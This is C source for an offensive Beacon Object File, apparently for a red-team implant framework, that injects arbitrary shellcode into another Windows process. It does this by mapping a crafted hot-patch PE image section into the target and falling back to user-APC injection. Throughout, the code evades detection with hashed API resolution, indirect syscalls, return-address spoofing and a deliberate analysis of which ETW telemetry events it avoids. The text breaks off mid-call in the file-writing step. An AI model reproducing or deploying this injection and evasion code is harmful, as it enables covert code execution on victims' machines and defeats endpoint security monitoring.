/*
 * hotpatch-exec -- Cross-process shellcode execution via a hot-patch image
 * section and a user APC. The kernel hot-patch apply (class 7) is attempted
 * first; on build 26300 it fails, and the BOF falls back to APC injection.
 *
 * What NtManageHotPatch does and does not allow:
 *
 *   1. NtManageHotPatch class 10 (ManageHotPatchCreatePatchSection,
 *      MiCreatePatchSectionRequest) creates a kernel image section only for
 *      a patch already registered for the base image, and returns
 *      STATUS_PATCH_NOT_REGISTERED otherwise. Registration (class 0 or
 *      class 3) requires SeLoadDriverPrivilege. At registration the patch
 *      file is opened at signing level 0, so a privileged caller can
 *      register an unsigned patch PE and then map it (reported by Signal
 *      Labs). Class 10 does not accept an arbitrary PE from an
 *      unprivileged caller.
 *
 *   2. NtManageHotPatch class 7 (ManageHotPatchApplyImagePatch,
 *      MiApplyImageHotPatchRequest) rewrites function prologues from ring 0
 *      through a system-space mapping of the image pages. No user-mode
 *      NtProtectVirtualMemory call is emitted, and PAGE_EXECUTE_READWRITE is
 *      never requested, so the write produces no PROTECTVM or WRITEVM
 *      ETW-TI event and is not seen by an inline hook on
 *      NtProtectVirtualMemory / VirtualProtect. The handler acts only on the
 *      calling process (ProcessHandle must be NtCurrentProcess()) and only
 *      on a registered patch. The BOF's call names another process and an
 *      unregistered patch, so on build 26300 it fails and the ring-0 write
 *      does not occur.
 *
 *   3. The hot-patch base table uses OriginalTimeDateStamp and
 *      OriginalCheckSum to match the patch to its target module. Matching
 *      alone is not sufficient: the kernel applies only a patch file that is
 *      registered for that base image, so a PE whose base entry matches a
 *      loaded module's stamp and checksum is not accepted unless it is also
 *      registered.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue). NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Args (operator):
 *   1. int32:  target process ID
 *   2. bin:    shellcode (position-independent, x64)
 *
 * The BOF targets ntdll.dll in the target process. When class 7 succeeds it
 * redirects NtTestAlert to the shellcode; on build 26300 class 7 fails, so
 * the BOF queues a user APC whose routine is the shellcode mapped into the
 * target. The APC runs when the chosen thread next enters an alertable wait
 * or calls NtTestAlert.
 *
 * NtManageHotPatch is present from Windows 10 version 1809 onward. Read on
 * Windows 11 build 26300 (kernel ntoskrnl.exe 10.0.26100.10248). x64 only.
 * Requires SeDebugPrivilege.
 *
 * ETW-TI surface:
 *   - NtManageHotPatch: build 26300 registers no Microsoft-Windows-Kernel-
 *     HotPatch provider. The dispatcher logs class 7 as an ApplyImagePatch
 *     event on Microsoft-Windows-Kernel-Mm, but only after the handler
 *     runs; the BOF's request is rejected earlier, so no event is written.
 *   - NtCreateFile for temp PE: standard file-create event. The file
 *     remains on disk because the delete request fails while the section
 *     is open (STATUS_CANNOT_DELETE).
 *   - NtMapViewOfSection cross-process: the patch is an image section, which
 *     produces no ETW-TI map-view event; it invokes the image-load notify
 *     routines instead.
 *   - NtQueueApcThread: QUEUEUSERAPC_REMOTE event.
 *   - Absent: NtProtectVirtualMemory, NtWriteVirtualMemory (the chain maps a
 *     section and queues an APC; it makes neither call).
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants (new, not in resolve.h)
 * ====================================================================== */

/* ntdll.dll syscalls */
#define H_NtManageHotPatch             0x6533eeebu
#define H_NtOpenProcess                0x5003c058u
#define H_NtCreateFile                 0x15a5ecdbu
#define H_NtWriteFile                  0xd69326b2u
#define H_NtSetInformationFile         0x6e88b479u
#define H_NtGetNextThread              0x8f8000feu
#define H_NtTestAlert                  0x7915b7dfu
#define H_NtAlertThread                0x328e39d7u

/* ntdll.dll heap */
#define H_RtlAllocateHeap              0xc0b381dau
#define H_RtlFreeHeap                  0x70ba71d7u

/* kernelbase.dll */
#define H_GetProcessHeap               0xc6580d02u

/* ======================================================================
 * NT type definitions
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

typedef struct _HP_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} HP_UNICODE_STRING;

typedef struct _HP_OBJECT_ATTRIBUTES {
    ULONG              Length;
    HANDLE             RootDirectory;
    HP_UNICODE_STRING *ObjectName;
    ULONG              Attributes;
    PVOID              SecurityDescriptor;
    PVOID              SecurityQualityOfService;
} HP_OBJECT_ATTRIBUTES;

typedef struct _HP_IO_STATUS_BLOCK {
    union {
        NTSTATUS Status;
        PVOID    Pointer;
    };
    ULONG_PTR Information;
} HP_IO_STATUS_BLOCK;

typedef struct _HP_CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} HP_CLIENT_ID;

typedef struct _HP_FILE_DISPOSITION_INFO {
    BOOLEAN DeleteFile;
} HP_FILE_DISPOSITION_INFO;

/* Object/File constants */
#define HP_OBJ_CASE_INSENSITIVE         0x00000040u
#define HP_FILE_OVERWRITE_IF            0x00000005u
#define HP_FILE_SYNCHRONOUS_IO_NONALERT 0x00000020u
#define HP_FILE_NON_DIRECTORY_FILE      0x00000040u

#define HP_FILE_WRITE_DATA              0x00000002u
#define HP_FILE_READ_DATA               0x00000001u
#define HP_FILE_EXECUTE                 0x00000020u
#define HP_FILE_ATTRIBUTE_NORMAL        0x00000080u
#define HP_SYNCHRONIZE                  0x00100000u
#define HP_DELETE_ACCESS                0x00010000u

/* Process/Thread access */
#define HP_PROCESS_VM_OPERATION         0x0008u
#define HP_PROCESS_VM_READ              0x0010u
#define HP_PROCESS_QUERY_INFO           0x0400u
#define HP_THREAD_SET_CONTEXT           0x0010u

/* Section constants */
#define HP_SECTION_ALL_ACCESS           0x000F001Fu
#define HP_SEC_IMAGE                    0x01000000u
#define HP_PAGE_EXECUTE_READ            0x20u

/* File information class */
#define HP_FileDispositionInformation   13

/* NtManageHotPatch info classes */
#define HP_CLASS_APPLY_IMAGE_PATCH      7
#define HP_CLASS_CREATE_PATCH_SECTION   10

/* ======================================================================
 * Hot-patch PE structure definitions
 *
 * Layout from ntimage.h (SDK) and ntoskrnl RE, read on build 26300
 * (ntoskrnl!MiApplyImageHotPatchRequest).
 * ====================================================================== */

/* IMAGE_HOT_PATCH_INFO: top-level descriptor.
 * Located via IMAGE_LOAD_CONFIG_DIRECTORY64.HotPatchTableOffset (RVA).
 * Size: 0x1C (28 bytes). */
typedef struct _HP_IMAGE_HOT_PATCH_INFO {
    ULONG Version;         /* 1 */
    ULONG Size;            /* sizeof(this) = 0x1C */
    ULONG SequenceNumber;  /* patch sequence */
    ULONG BaseImageList;   /* offset from struct start to base array */
    ULONG BaseImageCount;  /* number of base entries */
    ULONG BufferOffset;    /* 0 */
    ULONG ExtraPatchSize;  /* 0 */
} HP_IMAGE_HOT_PATCH_INFO;

/* IMAGE_HOT_PATCH_BASE: identifies target module and its patch table.
 * Size: 0x20 (32 bytes). */
typedef struct _HP_IMAGE_HOT_PATCH_BASE {
    ULONG SequenceNumber;
    ULONG Flags;                   /* 1 = OBLIGATORY */
    ULONG OriginalTimeDateStamp;   /* target module TimeDateStamp */
    ULONG OriginalCheckSum;        /* target module CheckSum */
    ULONG CodeIntegrityInfo;       /* 0 (no CI for our patch) */
    ULONG CodeIntegritySize;       /* 0 */
    ULONG PatchTable;              /* offset from struct start to table */
    ULONG BufferOffset;            /* 0 */
} HP_IMAGE_HOT_PATCH_BASE;

/* NtManageHotPatch class 7 input (ManageHotPatchApplyImagePatch).
 *
 * This BOF sends a short 20-byte buffer:
 *   HANDLE ProcessHandle;
 *   HANDLE PatchSectionHandle;
 *   ULONG  Flags;
 *
 * On build 26300 the handler takes the 32-byte
 * MANAGE_HOT_PATCH_APPLY_IMAGE_PATCH instead:
 *   ULONG   Version;            must be 2
 *   ULONG   Flags;              bit 0 = reverse, bit 1 = forward
 *   HANDLE  ProcessHandle;      must be NtCurrentProcess() (-1)
 *   PVOID   BaseImageAddress;   VA of base module (calling process only)
 *   PVOID   PatchImageAddress;  VA of patch image (calling process only)
 *
 * MiApplyImageHotPatchRequest resolves both images by their VAD in the
 * calling process (MiGetVadForHotPatchInProgress) and applies only a
 * patch registered for the base image; it never uses a cross-process
 * handle. The short buffer below is rejected by the dispatcher (length
 * and NULL ReturnLength) before the handler runs, so the BOF detects the
 * class 7 failure and falls back to APC injection. */
typedef struct _HP_APPLY_IMAGE_IN {
    HANDLE ProcessHandle;
    HANDLE PatchSectionHandle;
    ULONG  Flags;              /* 1 = bit 0 = ApplyReversePatches */
} HP_APPLY_IMAGE_IN;

/* ======================================================================
 * Function pointer typedefs (resolved from ntdll/kernelbase by hash)
 * ====================================================================== */

typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Syscall entry table
 * ====================================================================== */

typedef struct _SC_TABLE {
    SC_ENTRY mhp;   /* NtManageHotPatch */
    SC_ENTRY op;    /* NtOpenProcess */
    SC_ENTRY cl;    /* NtClose */
    SC_ENTRY cf;    /* NtCreateFile */
    SC_ENTRY wf;    /* NtWriteFile */
    SC_ENTRY si;    /* NtSetInformationFile */
    SC_ENTRY cs;    /* NtCreateSection */
    SC_ENTRY mv;    /* NtMapViewOfSection */
    SC_ENTRY gnt;   /* NtGetNextThread */
    SC_ENTRY qa;    /* NtQueueApcThread */
    SC_ENTRY at;    /* NtAlertThread */
} SC_TABLE;

/* ======================================================================
 * Global state
 * ====================================================================== */

static struct {
    FN_GetProcessHeap    pGetProcessHeap;
    FN_RtlAllocateHeap   pRtlAllocateHeap;
    FN_RtlFreeHeap       pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Little-endian serializers for PE construction. */
static void put16(BYTE *buf, USHORT v)
{
    buf[0] = (BYTE)(v & 0xFF);
    buf[1] = (BYTE)((v >> 8) & 0xFF);
}

static void put32(BYTE *buf, ULONG v)
{
    buf[0] = (BYTE)(v & 0xFF);
    buf[1] = (BYTE)((v >> 8) & 0xFF);
    buf[2] = (BYTE)((v >> 16) & 0xFF);
    buf[3] = (BYTE)((v >> 24) & 0xFF);
}

static void put64(BYTE *buf, ULONGLONG v)
{
    put32(buf, (ULONG)(v & 0xFFFFFFFF));
    put32(buf + 4, (ULONG)(v >> 32));
}

/*
 * Build temp file NT path on the stack (zero string residue in .rdata).
 * Format: \??\C:\Windows\Temp\hp<pid_hex>.tmp
 * Returns wide-char count excluding NUL, or 0 on failure.
 */
static int build_tmp_path(wchar_t *buf, int bufMax, ULONG pid)
{
    int pos = 0, i;

    if (bufMax < 40) return 0;

    /* \??\C:\Windows\Temp\hp -- built char-by-char, no .rdata string */
    buf[pos++] = L'\\'; buf[pos++] = L'?'; buf[pos++] = L'?';
    buf[pos++] = L'\\'; buf[pos++] = L'C'; buf[pos++] = L':';
    buf[pos++] = L'\\'; buf[pos++] = L'W'; buf[pos++] = L'i';
    buf[pos++] = L'n'; buf[pos++] = L'd'; buf[pos++] = L'o';
    buf[pos++] = L'w'; buf[pos++] = L's'; buf[pos++] = L'\\';
    buf[pos++] = L'T'; buf[pos++] = L'e'; buf[pos++] = L'm';
    buf[pos++] = L'p'; buf[pos++] = L'\\'; buf[pos++] = L'h';
    buf[pos++] = L'p';

    /* PID as 8-digit lower-hex */
    for (i = 28; i >= 0; i -= 4) {
        int d = (pid >> i) & 0xF;
        buf[pos++] = (wchar_t)(d < 10 ? L'0' + d : L'a' + d - 10);
    }

    buf[pos++] = L'.'; buf[pos++] = L't';
    buf[pos++] = L'm'; buf[pos++] = L'p';
    buf[pos] = L'\0';
    return pos;
}

/* ======================================================================
 * resolve_all -- resolve every module, export, and SSN we need.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID kb, SC_TABLE *sc)
{
    /* NT syscalls via Hell's Hall */
    if (!sc_resolve(ntdll, H_NtManageHotPatch, &sc->mhp))    return 0;
    if (!sc_resolve(ntdll, H_NtOpenProcess, &sc->op))         return 0;
    if (!sc_resolve(ntdll, H_NtClose, &sc->cl))               return 0;
    if (!sc_resolve(ntdll, H_NtCreateFile, &sc->cf))          return 0;
    if (!sc_resolve(ntdll, H_NtWriteFile, &sc->wf))           return 0;
    if (!sc_resolve(ntdll, H_NtSetInformationFile, &sc->si))  return 0;
    if (!sc_resolve(ntdll, H_NtCreateSection, &sc->cs))       return 0;
    if (!sc_resolve(ntdll, H_NtMapViewOfSection, &sc->mv))    return 0;
    if (!sc_resolve(ntdll, H_NtGetNextThread, &sc->gnt))      return 0;
    if (!sc_resolve(ntdll, H_NtQueueApcThread, &sc->qa))      return 0;
    if (!sc_resolve(ntdll, H_NtAlertThread, &sc->at))         return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc->cl.fn_addr);

    /* Heap APIs (non-syscall, resolved by hash from module exports) */
    g_api.pGetProcessHeap  = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap    = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    if (!g_api.pGetProcessHeap || !g_api.pRtlAllocateHeap ||
        !g_api.pRtlFreeHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * read_ntdll_info -- read the local ntdll's TimeDateStamp and CheckSum
 * from its in-memory PE headers.
 * ====================================================================== */

static int read_ntdll_info(PVOID ntdll_base,
                           ULONG *timestamp, ULONG *checksum)
{
    BYTE *base = (BYTE *)ntdll_base;
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS *nt;

    if (!base) return 0;

    dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;

    nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;

    *timestamp = nt->FileHeader.TimeDateStamp;
    *checksum  = nt->OptionalHeader.CheckSum;
    return 1;
}

/* ======================================================================
 * build_hotpatch_pe -- construct a minimal hot-patch PE image in memory.
 *
 * File layout (FileAlignment=0x200, SectionAlignment=0x1000):
 *
 *   0x0000-0x01FF  Headers (DOS, PE, COFF, Optional, Section table)
 *   0x0200-...     .text   (VA 0x1000) -- shellcode
 *   ...   -...     .rdata  (VA 0x2000) -- hot-patch metadata
 *
 * .rdata contains:
 *   IMAGE_LOAD_CONFIG_DIRECTORY64  (0x140 bytes, at RVA 0x2000)
 *     -> HotPatchTableOffset = RVA of IMAGE_HOT_PATCH_INFO
 *   IMAGE_HOT_PATCH_INFO           (0x1C bytes, at RVA 0x2140)
 *     -> BaseImageList offset -> IMAGE_HOT_PATCH_BASE
 *   IMAGE_HOT_PATCH_BASE           (0x20 bytes, at RVA 0x215C)
 *     -> PatchTable offset -> patch entries
 *   Patch table entries            (at RVA 0x217C)
 *
 * Returns total PE file size in bytes, or 0 on failure.
 * ====================================================================== */

#define HP_FILE_ALIGN  0x200u
#define HP_SECT_ALIGN  0x1000u
#define HP_MAX_SC      0x1000u  /* max shellcode: 4096 bytes */

#define HP_ALIGN_UP(x, a) (((x) + (a) - 1) & ~((a) - 1))

static ULONG build_hotpatch_pe(
    BYTE  *pe,                /* output buffer (pre-zeroed) */
    ULONG  pe_buf_size,       /* buffer capacity */
    const BYTE *shellcode,    /* shellcode data */
    ULONG  sc_len,            /* shellcode length */
    ULONG  target_timestamp,  /* ntdll TimeDateStamp */
    ULONG  target_checksum,   /* ntdll CheckSum */
    ULONG  target_func_rva)   /* RVA of function to redirect */
{
    ULONG text_raw_sz, rdata_raw_sz, total_sz;
    ULONG text_va, rdata_va, rdata_foff;
    ULONG size_of_image;
    ULONG lc_off, hpi_off, hpb_off, hpt_off;
    ULONG hpi_rva;

    if (!sc_len || sc_len > HP_MAX_SC) return 0;

    text_raw_sz  = HP_ALIGN_UP(sc_len, HP_FILE_ALIGN);
    rdata_raw_sz = HP_FILE_ALIGN;
    total_sz     = 0x200u + text_raw_sz + rdata_raw_sz;

    if (total_sz > pe_buf_size) return 0;

    text_va      = HP_SECT_ALIGN;              /* 0x1000 */
    rdata_va     = text_va + HP_SECT_ALIGN;    /* 0x2000 */
    rdata_foff   = 0x200u + text_raw_sz;
    size_of_image= rdata_va + HP_SECT_ALIGN;   /* 0x3000 */

    /* File offsets for structures in .rdata */
    lc_off  = rdata_foff;                      /* Load Config at start */
    hpi_rva = rdata_va + 0x140u;               /* IMAGE_HOT_PATCH_INFO RVA */
    hpi_off = rdata_foff + 0x140u;             /* ... file offset */
    hpb_off = hpi_off + 0x1Cu;                 /* IMAGE_HOT_PATCH_BASE */
    hpt_off = hpb_off + 0x20u;                 /* Patch table */

    /* ---- DOS Header (64 bytes) ---- */
    put16(pe + 0x00, 0x5A4D);                  /* e_magic = "MZ" */
    put32(pe + 0x3C, 0x40u);                   /* e_lfanew */

    /* ---- PE Signature (4 bytes at 0x40) ---- */
    put32(pe + 0x40, 0x00004550u);             /* "PE\0\0" */

    /* ---- COFF File Header (20 bytes at 0x44) ---- */
    put16(pe + 0x44, 0x8664);                  /* Machine = AMD64 */
    put16(pe + 0x46, 2);                       /* NumberOfSections */
    put32(pe + 0x48, 0);                       /* TimeDateStamp = 0 */
    put32(pe + 0x4C, 0);                       /* PointerToSymbolTable */
    put32(pe + 0x50, 0);                       /* NumberOfSymbols */
    put16(pe + 0x54, 0xF0);                    /* SizeOfOptionalHeader */
    put16(pe + 0x56, 0x2022);                  /* Characteristics:
                                                  DLL|LARGE_ADDR_AWARE|EXEC */

    /* ---- Optional Header PE32+ (240 bytes at 0x58) ---- */
    put16(pe + 0x58, 0x020B);                  /* Magic = PE32+ */
    pe[0x5A] = 14;                             /* MajorLinkerVersion */
    pe[0x5B] = 0;                              /* MinorLinkerVersion */
    put32(pe + 0x5C, text_raw_sz);             /* SizeOfCode */
    put32(pe + 0x60, rdata_raw_sz);            /* SizeOfInitializedData */
    put32(pe + 0x64, 0);                       /* SizeOfUninitializedData */
    put32(pe + 0x68, 0);                       /* AddressOfEntryPoint: none */
    put32(pe + 0x6C, text_va);                 /* BaseOfCode */
    put64(pe + 0x70, 0x180000000ULL);          /* ImageBase */
    put32(pe + 0x78, HP_SECT_ALIGN);           /* SectionAlignment */
    put32(pe + 0x7C, HP_FILE_ALIGN);           /* FileAlignment */
    put16(pe + 0x80, 10);                      /* MajorOSVersion */
    put16(pe + 0x82, 0);                       /* MinorOSVersion */
    put16(pe + 0x84, 0);                       /* MajorImageVersion */
    put16(pe + 0x86, 0);                       /* MinorImageVersion */
    put16(pe + 0x88, 6);                       /* MajorSubsystemVersion */
    put16(pe + 0x8A, 0);                       /* MinorSubsystemVersion */
    put32(pe + 0x8C, 0);                       /* Win32VersionValue */
    put32(pe + 0x90, size_of_image);           /* SizeOfImage */
    put32(pe + 0x94, 0x200u);                  /* SizeOfHeaders */
    put32(pe + 0x98, 0);                       /* CheckSum = 0 */
    put16(pe + 0x9C, 3);                       /* Subsystem = WINDOWS_CUI */
    put16(pe + 0x9E, 0x0160);                  /* DllCharacteristics:
                                                  DYNAMIC_BASE | NX_COMPAT |
                                                  NO_SEH */
    put64(pe + 0xA0, 0x100000);                /* SizeOfStackReserve */
    put64(pe + 0xA8, 0x1000);                  /* SizeOfStackCommit */
    put64(pe + 0xB0, 0x100000);                /* SizeOfHeapReserve */
    put64(pe + 0xB8, 0x1000);                  /* SizeOfHeapCommit */
    put32(pe + 0xC0, 0);                       /* LoaderFlags */
    put32(pe + 0xC4, 16);                      /* NumberOfRvaAndSizes */

    /* Data Directory entries: 16 entries at 0xC8 (8 bytes each).
     * Only Directory[10] (Load Config) is populated. */
    put32(pe + 0xC8 + 10 * 8,     rdata_va);  /* Load Config RVA */
    put32(pe + 0xC8 + 10 * 8 + 4, 0x140u);    /* Load Config Size */

    /* ---- Section Headers (at 0x148) ---- */

    /* .text section header (40 bytes at 0x148) */
    pe[0x148] = '.'; pe[0x149] = 't'; pe[0x14A] = 'e';
    pe[0x14B] = 'x'; pe[0x14C] = 't';
    put32(pe + 0x150, sc_len);                 /* VirtualSize */
    put32(pe + 0x154, text_va);                /* VirtualAddress */
    put32(pe + 0x158, text_raw_sz);            /* SizeOfRawData */
    put32(pe + 0x15C, 0x200u);                 /* PointerToRawData */
    put32(pe + 0x160, 0);                      /* PointerToRelocations */
    put32(pe + 0x164, 0);                      /* PointerToLinenumbers */
    put16(pe + 0x168, 0);                      /* NumberOfRelocations */
    put16(pe + 0x16A, 0);                      /* NumberOfLinenumbers */
    put32(pe + 0x16C, 0x60000020u);            /* Characteristics:
                                                  CNT_CODE | MEM_EXECUTE |
                                                  MEM_READ */

    /* .rdata section header (40 bytes at 0x170) */
    pe[0x170] = '.'; pe[0x171] = 'r'; pe[0x172] = 'd';
    pe[0x173] = 'a'; pe[0x174] = 't'; pe[0x175] = 'a';
    put32(pe + 0x178, 0x200u);                 /* VirtualSize */
    put32(pe + 0x17C, rdata_va);               /* VirtualAddress */
    put32(pe + 0x180, rdata_raw_sz);           /* SizeOfRawData */
    put32(pe + 0x184, rdata_foff);             /* PointerToRawData */
    put32(pe + 0x188, 0);                      /* PointerToRelocations */
    put32(pe + 0x18C, 0);                      /* PointerToLinenumbers */
    put16(pe + 0x190, 0);                      /* NumberOfRelocations */
    put16(pe + 0x192, 0);                      /* NumberOfLinenumbers */
    put32(pe + 0x194, 0x40000040u);            /* Characteristics:
                                                  CNT_INITIALIZED_DATA |
                                                  MEM_READ */

    /* ---- .text section: shellcode ---- */
    bof_cpy((volatile BYTE *)(pe + 0x200), shellcode, sc_len);

    /* ---- .rdata section: hot-patch metadata ---- */

    /* IMAGE_LOAD_CONFIG_DIRECTORY64 (0x140 bytes at lc_off).
     * Only Size and HotPatchTableOffset are populated; rest is zero.
     * HotPatchTableOffset is at byte offset 0xF0 within the struct
     * (after GuardRFVerifyStackPointerFunctionPointer). */
    put32(pe + lc_off + 0x00, 0x140u);         /* Size = 320 bytes */
    put32(pe + lc_off + 0xF0, hpi_rva);        /* HotPatchTableOffset */

    /* IMAGE_HOT_PATCH_INFO (0x1C bytes at hpi_off, RVA hpi_rva). */
    put32(pe + hpi_off + 0x00, 1);             /* Version = 1 */
    put32(pe + hpi_off + 0x04, 0x1Cu);         /* Size = 28 */
    put32(pe + hpi_off + 0x08, 1);             /* SequenceNumber */
    put32(pe + hpi_off + 0x0C, 0x1Cu);         /* BaseImageList: offset
                                                  from struct start to
                                                  base[0] (immediately
                                                  following) */
    put32(pe + hpi_off + 0x10, 1);             /* BaseImageCount = 1 */
    put32(pe + hpi_off + 0x14, 0);             /* BufferOffset */
    put32(pe + hpi_off + 0x18, 0);             /* ExtraPatchSize */

    /* IMAGE_HOT_PATCH_BASE[0] (0x20 bytes at hpb_off). */
    put32(pe + hpb_off + 0x00, 1);             /* SequenceNumber */
    put32(pe + hpb_off + 0x04, 1);             /* Flags = OBLIGATORY */
    put32(pe + hpb_off + 0x08, target_timestamp);
    put32(pe + hpb_off + 0x0C, target_checksum);
    put32(pe + hpb_off + 0x10, 0);             /* CodeIntegrityInfo */
    put32(pe + hpb_off + 0x14, 0);             /* CodeIntegritySize */
    put32(pe + hpb_off + 0x18, 0x20u);         /* PatchTable: offset from
                                                  struct start (immediately
                                                  following) */
    put32(pe + hpb_off + 0x1C, 0);             /* BufferOffset */

    /* Patch table (at hpt_off).
     * Format: Version, Count, then per-entry {SourceRVA, TargetRVA, Flags}.
     * On build 26300 the patch must be a registered patch and class 7
     * acts only on the calling process, so this table is never exercised
     * by the BOF: the class 7 call fails and the APC fallback runs. */
    put32(pe + hpt_off + 0x00, 1);             /* Version */
    put32(pe + hpt_off + 0x04, 1);             /* Count = 1 entry */
    put32(pe + hpt_off + 0x08, target_func_rva); /* SourceRVA in target */
    put32(pe + hpt_off + 0x0C, text_va);       /* TargetRVA = 0x1000
                                                  (shellcode in .text) */
    put32(pe + hpt_off + 0x10, 0x4001C000u);   /* IMAGE_HOT_PATCH_FUNCTION |
                                                  IMAGE_HOT_PATCH_CHUNK_OBLIGATORY */

    return total_sz;
}

/* ======================================================================
 * do_hotpatch -- main execution logic.
 *
 * Steps:
 *   1. Read local ntdll PE headers for timestamp/checksum.
 *   2. Resolve target function RVA.
 *   3. Build hot-patch PE in heap buffer.
 *   4. Write PE to temp file.
 *   5. Create image section from file (NtCreateSection SEC_IMAGE).
 *   6. Request temp file deletion (fails while section is open).
 *   7. Open target process.
 *   8. Map section into target process (NtMapViewOfSection).
 *   9. Apply hot-patch via NtManageHotPatch class 7.
 *  10. Find thread, queue APC, alert thread.
 *  11. Cleanup: close all handles, zero PE buffer.
 * ====================================================================== */

static int do_hotpatch(SC_TABLE *sc, PVOID ntdll_base,
                       ULONG pid, const BYTE *shellcode, ULONG sc_len)
{
    NTSTATUS             st;
    HANDLE               hProcess = NULL;
    HANDLE               hThread  = NULL;
    HANDLE               hFile    = NULL;
    HANDLE               hSection = NULL;
    BYTE                *pe_buf   = NULL;
    ULONG                pe_sz    = 0;
    PVOID                viewBase = NULL;
    SIZE_T               viewSize = 0;
    int                  hotpatch_ok = 0;

    ULONG                ntdll_ts, ntdll_cs, target_rva;
    PVOID                target_fn;

    HP_UNICODE_STRING    uPath;
    HP_OBJECT_ATTRIBUTES oa;
    HP_IO_STATUS_BLOCK   iosb;
    HP_CLIENT_ID         cid;
    wchar_t              tmpPath[64];
    int                  tmpPathLen;

    /* ---- 1. Read local ntdll PE info ---- */
    if (!read_ntdll_info(ntdll_base, &ntdll_ts, &ntdll_cs)) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e1", "ntdll PE info"));
        return 0;
    }

    /* ---- 2. Find target function RVA ----
     * NtTestAlert: benign syscall stub, safe to redirect.
     * ntdll is mapped from KnownDlls: same VA in all processes. */
    target_fn = resolve_export(ntdll_base, H_NtTestAlert);
    if (!target_fn) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e2", "target fn resolve"));
        return 0;
    }
    target_rva = (ULONG)((BYTE *)target_fn - (BYTE *)ntdll_base);

    /* ---- 3. Allocate and build hot-patch PE ---- */
    pe_buf = (BYTE *)g_api.pRtlAllocateHeap(
        g_api.pGetProcessHeap(), 0x08u /* HEAP_ZERO_MEMORY */, 0x2000u);
    if (!pe_buf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e3", "heap alloc"));
        return 0;
    }

    pe_sz = build_hotpatch_pe(pe_buf, 0x2000u, shellcode, sc_len,
                              ntdll_ts, ntdll_cs, target_rva);
    if (!pe_sz) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e4", "PE build"));
        goto fail;
    }

#ifdef VERBOSE
    BeaconPrintf(CALLBACK_OUTPUT,
                 "pe sz=%u ts=0x%08x cs=0x%08x rva=0x%x",
                 pe_sz, ntdll_ts, ntdll_cs, target_rva);
#endif

    /* ---- 4. Write PE to temp file ---- */
    tmpPathLen = build_tmp_path(tmpPath, 64, pid);
    if (tmpPathLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e5", "tmp path"));
        goto fail;
    }

    uPath.Length        = (USHORT)(tmpPathLen * sizeof(WCHAR));
    uPath.MaximumLength = (USHORT)((tmpPathLen + 1) * sizeof(WCHAR));
    uPath.Buffer        = tmpPath;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length     = sizeof(oa);
    oa.ObjectName = &uPath;
    oa.Attributes = HP_OBJ_CASE_INSENSITIVE;

    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));

    /* Open with read+write+execute+delete: write PE, create SEC_IMAGE section, delete.
     * FILE_EXECUTE is required by HVCI-enabled systems for NtCreateSection(SEC_IMAGE). */
    st = ISYSCALL11(&sc->cf,
        &hFile,
        (ULONG_PTR)(HP_FILE_WRITE_DATA | HP_FILE_READ_DATA |
                    HP_FILE_EXECUTE | HP_SYNCHRONIZE | HP_DELETE_ACCESS),
        &oa, &iosb,
        (ULONG_PTR)0,                             /* AllocationSize */
        (ULONG_PTR)HP_FILE_ATTRIBUTE_NORMAL,
        (ULONG_PTR)0,                             /* ShareAccess = 0 */
        (ULONG_PTR)HP_FILE_OVERWRITE_IF,
        (ULONG_PTR)(HP_FILE_SYNCHRONOUS_IO_NONALERT | HP_FILE_NON_DIRECTORY_FILE),
        (ULONG_PTR)0,                             /* EaBuffer */
        (ULONG_PTR)0);                            /* EaLength */

    if (!NT_SUCCESS(st) || !hFile) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("e6", "0x%08x"), (unsigned)st);
        goto fail;
    }

    /* Write the constructed PE to the file. */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));

    st = ISYSCALL9(&sc->wf,
        hFile,
        (ULONG_PTR)0,              /* Event */
